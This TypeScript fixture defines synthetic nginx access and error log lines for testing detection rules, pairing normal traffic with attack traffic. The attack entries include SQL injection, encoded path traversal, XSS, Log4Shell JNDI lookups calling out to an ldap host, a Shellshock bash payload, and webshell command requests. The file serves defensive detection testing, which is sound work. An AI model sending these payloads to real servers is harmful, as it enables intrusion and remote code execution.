/**
 * Synthetic nginx log lines for ci/nginx-lab.ts. Written by hand in the default formats of nginx:
 * access log `combined` (log_format in https://nginx.org/en/docs/http/ngx_http_log_module.html) and
 * the error log line "YYYY/MM/DD HH:MM:SS [level] pid#tid: *cid message, client: ..., server: ...".
 * Hosts are example.test names, addresses are from the documentation ranges (RFC 5737, RFC 3849).
 * No line comes from a real system.
 */
export type Ev = { name: string; kind: "access" | "error" | "other"; note: string; matrix?: boolean; line: string };

const UA_FF = "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0";
const t = "20/Dec/2026:10:15:30 +0000";
const acc = (ip: string, req: string, status: number, bytes: number, ua = UA_FF, ref = "-", user = "-") =>
  `${ip} - ${user} [${t}] "${req}" ${status} ${bytes} "${ref}" "${ua}"`;
const err = (level: string, msg: string) => `2026/12/20 10:15:30 [${level}] 1234#1234: *57 ${msg}`;

export const EVENTS: Ev[] = [
  // normal traffic: the rules written later must stay silent on these
  { name: "normal-get-page", kind: "access", matrix: true, note: "plain page view", line: acc("203.0.113.10", "GET /blog/wazuh-5/ HTTP/1.1", 200, 18432, UA_FF, "https://www.example.test/") },
  { name: "normal-static-304", kind: "access", note: "cached asset", line: acc("203.0.113.10", "GET /assets/app.css HTTP/2.0", 304, 0) },
  { name: "normal-login-post", kind: "access", note: "form login, body not logged", line: acc("203.0.113.11", "POST /login HTTP/1.1", 302, 154) },
  { name: "normal-search-union", kind: "access", note: "search for the words union and select, no SQL syntax", line: acc("203.0.113.12", "GET /search?q=union+station+select+menu HTTP/1.1", 200, 9120) },
  { name: "normal-404-favicon", kind: "access", note: "ordinary 404", line: acc("203.0.113.13", "GET /favicon.ico HTTP/1.1", 404, 153) },
  { name: "normal-ipv6", kind: "access", note: "IPv6 client", line: acc("2001:db8::25", "GET / HTTP/1.1", 200, 612) },
  { name: "normal-basic-auth-user", kind: "access", note: "remote_user filled by auth_basic", line: acc("203.0.113.14", "GET /admin/ HTTP/1.1", 200, 2048, UA_FF, "-", "editor") },
  { name: "normal-curl-healthcheck", kind: "access", note: "monitoring probe with curl", line: acc("192.0.2.50", "GET /healthz HTTP/1.1", 200, 2, "curl/8.5.0") },
  // attacks visible in the request line or headers
  { name: "sqli-union-select", kind: "access", note: "SQL injection, URL-encoded", line: acc("198.51.100.7", "GET /products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--%20 HTTP/1.1", 200, 5120) },
  { name: "sqli-sleep", kind: "access", note: "time-based SQL injection", line: acc("198.51.100.7", "GET /item.php?id=1%20AND%20SLEEP(5) HTTP/1.1", 200, 4100) },
  { name: "sqli-or-1-1", kind: "access", note: "boolean SQL injection, plain", line: acc("198.51.100.7", "GET /login.php?user=admin'%20or%20'1'='1 HTTP/1.1", 200, 900) },
  { name: "traversal-plain", kind: "access", note: "path traversal to /etc/passwd", line: acc("198.51.100.8", "GET /download?file=../../../../etc/passwd HTTP/1.1", 200, 1800) },
  { name: "traversal-encoded", kind: "access", note: "path traversal, %2e%2e%2f", line: acc("198.51.100.8", "GET /static/%2e%2e%2f%2e%2e%2fetc%2fpasswd HTTP/1.1", 400, 157) },
  { name: "xss-script-tag", kind: "access", note: "reflected XSS probe, encoded", line: acc("198.51.100.9", "GET /search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E HTTP/1.1", 200, 9000) },
  { name: "probe-dotenv", kind: "access", note: "secret file probe", line: acc("198.51.100.10", "GET /.env HTTP/1.1", 404, 153, "Mozilla/5.0 (compatible; scan)") },
  { name: "probe-git-config", kind: "access", note: "repository probe", line: acc("198.51.100.10", "GET /.git/config HTTP/1.1", 404, 153) },
  { name: "probe-wp-login", kind: "access", note: "CMS login probe on a site without WordPress", line: acc("198.51.100.10", "GET /wp-login.php HTTP/1.1", 404, 153) },
  { name: "probe-phpmyadmin", kind: "access", note: "admin panel probe", line: acc("198.51.100.10", "GET /phpmyadmin/index.php HTTP/1.1", 404, 153) },
  { name: "scanner-nikto", kind: "access", note: "scanner user agent", line: acc("198.51.100.11", "GET /cgi-bin/test.cgi HTTP/1.1", 404, 153, "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)") },
  { name: "scanner-sqlmap", kind: "access", note: "scanner user agent", line: acc("198.51.100.11", "GET /index.php?id=1 HTTP/1.1", 200, 4000, "sqlmap/1.8.12#stable (https://sqlmap.org)") },
  { name: "scanner-browser-ua", kind: "access", note: "path probe with an ordinary browser user agent", line: acc("198.51.100.11", "GET /server-status HTTP/1.1", 404, 153) },
  { name: "log4shell-ua", kind: "access", note: "JNDI lookup in the user agent", line: acc("198.51.100.12", "GET / HTTP/1.1", 200, 612, "${jndi:ldap://198.51.100.12:1389/a}") },
  { name: "shellshock-ua", kind: "access", note: "Bash function definition in the user agent", line: acc("198.51.100.12", "GET /cgi-bin/status HTTP/1.1", 404, 153, "() { :; }; /bin/bash -c 'id'") },
  { name: "tls-on-http-port", kind: "access", note: "TLS handshake sent to a plain HTTP port", line: `198.51.100.13 - - [${t}] "\\x16\\x03\\x01\\x00\\xF1\\x01\\x00\\x00\\xED\\x03\\x03" 400 157 "-" "-"` },
  { name: "connect-proxy-probe", kind: "access", note: "open proxy probe", line: acc("198.51.100.14", "CONNECT www.example.org:443 HTTP/1.1", 400, 157, "-") },
  { name: "post-webshell", kind: "access", note: "POST to a PHP file in an upload directory", line: acc("198.51.100.15", "POST /uploads/cmd.php HTTP/1.1", 200, 45) },
  // added after the first lab run (50630247545): gaps and edge cases
  { name: "sqli-post-query", kind: "access", note: "SQL injection in the query string of a POST", line: acc("198.51.100.7", "POST /search?q=1%20UNION%20SELECT%201,2,3 HTTP/1.1", 200, 900) },
  { name: "sqli-mixed-case", kind: "access", note: "SQL keywords in mixed case", line: acc("198.51.100.7", "GET /p?id=1%20UnIoN%20SeLeCt%201,2 HTTP/1.1", 200, 900) },
  { name: "jndi-url-encoded", kind: "access", note: "JNDI lookup URL-encoded in the query", line: acc("198.51.100.12", "GET /?x=%24%7Bjndi%3Aldap%3A%2F%2F198.51.100.12%2Fa%7D HTTP/1.1", 200, 612) },
  { name: "jndi-referrer", kind: "access", note: "JNDI lookup in the referrer", line: acc("198.51.100.12", "GET / HTTP/1.1", 200, 612, UA_FF, "${jndi:dns://198.51.100.12/a}") },
  { name: "jndi-nested", kind: "access", note: "nested lookup that hides the jndi keyword", line: acc("198.51.100.12", "GET / HTTP/1.1", 200, 612, "${${lower:j}ndi:ldap://198.51.100.12/a}") },
  { name: "jndi-upper", kind: "access", note: "JNDI keyword in capitals", line: acc("198.51.100.12", "GET / HTTP/1.1", 200, 612, "${JNDI:ldap://198.51.100.12/a}") },
  { name: "probe-dotenv-production", kind: "access", note: "secret file probe, variant", line: acc("198.51.100.10", "GET /app/.env.production HTTP/1.1", 404, 153) },
  { name: "probe-aws-credentials", kind: "access", note: "secret file probe", line: acc("198.51.100.10", "GET /.aws/credentials HTTP/1.1", 404, 153) },
  { name: "served-dotenv", kind: "access", note: "secret file answered with 200", line: acc("198.51.100.10", "GET /.env HTTP/1.1", 200, 431) },
  { name: "served-git-config", kind: "access", note: "repository file answered with 200", line: acc("198.51.100.10", "GET /.git/config HTTP/1.1", 200, 92) },
  { name: "normal-envoy-path", kind: "access", note: "path that starts with .env but is not a secret file", line: acc("203.0.113.15", "GET /docs/.envoy/listeners.html HTTP/1.1", 200, 3100) },
  { name: "traversal-encoded-one", kind: "access", note: "one encoded ../ step", line: acc("198.51.100.8", "GET /files?name=..%2fconfig.php HTTP/1.1", 200, 120) },
  { name: "traversal-encoded-upper", kind: "access", note: "encoded traversal in capitals", line: acc("198.51.100.8", "GET /static/%2E%2E%2F%2E%2E%2Fetc%2Fshadow HTTP/1.1", 400, 157) },
  { name: "traversal-double-encoded", kind: "access", note: "double-encoded traversal", line: acc("198.51.100.8", "GET /static/%252e%252e%252fetc%252fpasswd HTTP/1.1", 400, 157) },
  { name: "webshell-get-uploads", kind: "access", note: "GET to a PHP file in an upload directory", line: acc("198.51.100.15", "GET /wp-content/uploads/2026/12/x.php?cmd=id HTTP/1.1", 200, 12) },
  { name: "normal-upload-pdf", kind: "access", note: "ordinary file from an upload directory", line: acc("203.0.113.16", "GET /uploads/report-2026.pdf HTTP/1.1", 200, 88231) },
  { name: "normal-upload-handler", kind: "access", note: "upload form handler, not inside an upload directory", line: acc("203.0.113.16", "POST /upload.php HTTP/1.1", 200, 230) },
  { name: "main-format-xff", kind: "access", note: "nginx.org package log_format main: combined plus \"$http_x_forwarded_for\"", line: `${acc("192.0.2.10", "GET /blog/ HTTP/1.1", 200, 18432)} "198.51.100.30"` },
  { name: "main-format-no-xff", kind: "access", note: "log_format main without a forwarded header", line: `${acc("203.0.113.10", "GET /blog/ HTTP/1.1", 200, 18432)} "-"` },
  // error log
  { name: "error-open-failed", kind: "error", matrix: true, note: "file not found", line: err("error", 'open() "/usr/share/nginx/html/.env" failed (2: No such file or directory), client: 198.51.100.10, server: www.example.test, request: "GET /.env HTTP/1.1", host: "www.example.test"') },
  { name: "error-auth-mismatch", kind: "error", note: "auth_basic wrong password", line: err("error", 'user "admin": password mismatch, client: 198.51.100.16, server: www.example.test, request: "GET /admin/ HTTP/1.1", host: "www.example.test"') },
  { name: "error-auth-unknown-user", kind: "error", note: "auth_basic unknown user", line: err("error", 'user "root" was not found in "/etc/nginx/.htpasswd", client: 198.51.100.16, server: www.example.test, request: "GET /admin/ HTTP/1.1", host: "www.example.test"') },
  { name: "error-limit-req", kind: "error", note: "limit_req rejected a request", line: err("error", 'limiting requests, excess: 10.520 by zone "perip", client: 198.51.100.17, server: www.example.test, request: "GET /login HTTP/1.1", host: "www.example.test"') },
  { name: "error-modsecurity", kind: "error", note: "ModSecurity-nginx connector message in the error log", line: err("error", '[client 198.51.100.7] ModSecurity: Access denied with code 403 (phase 2). Matched "Operator `Ge\' with parameter `5\' against variable `TX:ANOMALY_SCORE\' (Value: `5\' ) [file "/etc/nginx/modsec/coreruleset/rules/REQUEST-949-BLOCKING-EVALUATION.conf"] [line "81"] [id "949110"] [rev ""] [msg "Inbound Anomaly Score Exceeded (Total Score: 5)"] [data ""] [severity "2"] [ver "OWASP_CRS/4.10.0"] [maturity "0"] [accuracy "0"] [tag "anomaly-evaluation"] [hostname "192.0.2.1"] [uri "/products"] [unique_id "173469333012.345678"] [ref ""], client: 198.51.100.7, server: www.example.test, request: "GET /products?id=1%27%20UNION%20SELECT HTTP/1.1", host: "www.example.test"') },
  { name: "error-upstream-refused", kind: "error", note: "backend down", line: err("error", 'connect() failed (111: Connection refused) while connecting to upstream, client: 203.0.113.10, server: www.example.test, request: "GET /api/ HTTP/1.1", upstream: "http://127.0.0.1:8080/api/", host: "www.example.test"') },
  { name: "error-ssl-handshake", kind: "error", note: "TLS handshake failure", line: `2026/12/20 10:15:30 [info] 1234#1234: *58 SSL_do_handshake() failed (SSL: error:0A00006C:SSL routines::bad key share) while SSL handshaking, client: 198.51.100.18, server: 0.0.0.0:443` },
  { name: "error-emerg-config", kind: "error", note: "startup failure", line: `2026/12/20 10:15:30 [emerg] 1201#1201: unknown directive "servr_name" in /etc/nginx/sites-enabled/default:3` },
  // other formats on the same agent
  { name: "apache-combined-same-shape", kind: "other", note: "Apache combined line, byte-identical in shape to nginx combined", line: acc("203.0.113.20", "GET /index.html HTTP/1.1", 200, 512) },
];
